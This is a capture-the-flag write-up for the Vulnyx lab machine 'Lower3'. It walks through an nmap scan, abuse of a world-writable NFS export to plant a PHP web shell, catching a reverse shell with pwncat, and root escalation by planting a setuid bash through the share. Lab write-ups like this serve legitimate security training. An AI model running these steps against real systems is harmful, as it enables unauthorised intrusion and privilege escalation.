---
date: 2025-03-20T12:51:05+08:00
title : 'Vulnyx-Lower3'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.31.92 -p $ports -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-20 00:50 EDT
Nmap scan report for lower3 (192.168.31.92)
Host is up (0.00073s latency).

PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp    open  http     Apache httpd 2.4.56 ((Debian))
|_http-server-header: Apache/2.4.56 (Debian)
|_http-title: Apache2 Debian Default Page: It works
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3           2049/udp   nfs
|   100003  3           2049/udp6  nfs
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      38753/udp6  mountd
|   100005  1,2,3      48793/tcp6  mountd
|   100005  1,2,3      51863/tcp   mountd
|   100005  1,2,3      52897/udp   mountd
|   100021  1,3,4      44075/tcp6  nlockmgr
|   100021  1,3,4      44715/tcp   nlockmgr
|   100021  1,3,4      52701/udp6  nlockmgr
|   100021  1,3,4      56753/udp   nlockmgr
|   100227  3           2049/tcp   nfs_acl
|   100227  3           2049/tcp6  nfs_acl
|   100227  3           2049/udp   nfs_acl
|_  100227  3           2049/udp6  nfs_acl
2049/tcp  open  nfs      3-4 (RPC #100003)
44715/tcp open  nlockmgr 1-4 (RPC #100021)
45387/tcp open  mountd   1-3 (RPC #100005)
47687/tcp open  mountd   1-3 (RPC #100005)
51863/tcp open  mountd   1-3 (RPC #100005)
MAC Address: 08:00:27:03:8D:4C (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 9.66 seconds

$ showmount -e 192.168.31.92
Export list for 192.168.31.92:
/var/www/html *

$ sudo mount -t nfs 192.168.31.92:/var/www/html /mnt/tmp

$ mv re/2.php /mnt/tmp
$ sudo umount /mnt/tmp

$ curl http://192.168.31.92/2.php
$ pwncat-cs -lp 1234
[01:00:42] Welcome to pwncat 🐈!                                                                         __main__.py:164
[01:00:44] received connection from 192.168.31.92:58654                                                       bind.py:84
[01:00:44] 192.168.31.92:58654: registered new host w/ db                                                 manager.py:957
(local) pwncat$
(remote) low@lower3:/var/www/html$ id
uid=1000(low) gid=1000(low) groups=1000(low)

(remote) low@lower3:/var/www/html$ ls -la
total 32
drwxrwxrwx 2 low low  4096 Mar 20 05:58 .
drwxr-xr-x 3 low low  4096 Mar  9 13:21 ..
-rw-rw-r-- 1 low low  8955 Mar 20 05:58 2.php
-rw------- 1 low low 10701 Jun 12  2023 index.html
```

在挂载的目录里面，使用root用户

```text
(remote) low@lower3:/var/www/html$ cp /bin/bash .
(remote) low@lower3:/var/www/html$ ls -la
total 1240
drwxrwxrwx 2 low low    4096 Mar 20 08:54 .
drwxr-xr-x 3 low low    4096 Mar  9 13:21 ..
-rw-rw-r-- 1 low low    8955 Mar 20 05:58 2.php
-rwxr-xr-x 1 low low 1234376 Mar 20 08:54 bash
-rw------- 1 low low   10701 Jun 12  2023 index.html

# chown root bash; chgrp root bash
# chmod +s bash
(remote) low@lower3:/var/www/html$ ./bash -p
(remote) root@lower3:/var/www/html# id
uid=1000(low) gid=1000(low) euid=0(root) egid=0(root) groups=0(root),1000(low)

(remote) root@lower3:/root# cat root.txt
da0a4e93754fe6808c69909fe8c36a54

(remote) root@lower3:/home/low# cat user.txt
eed0bec06e4dc67b60d8bd762a843d75
```
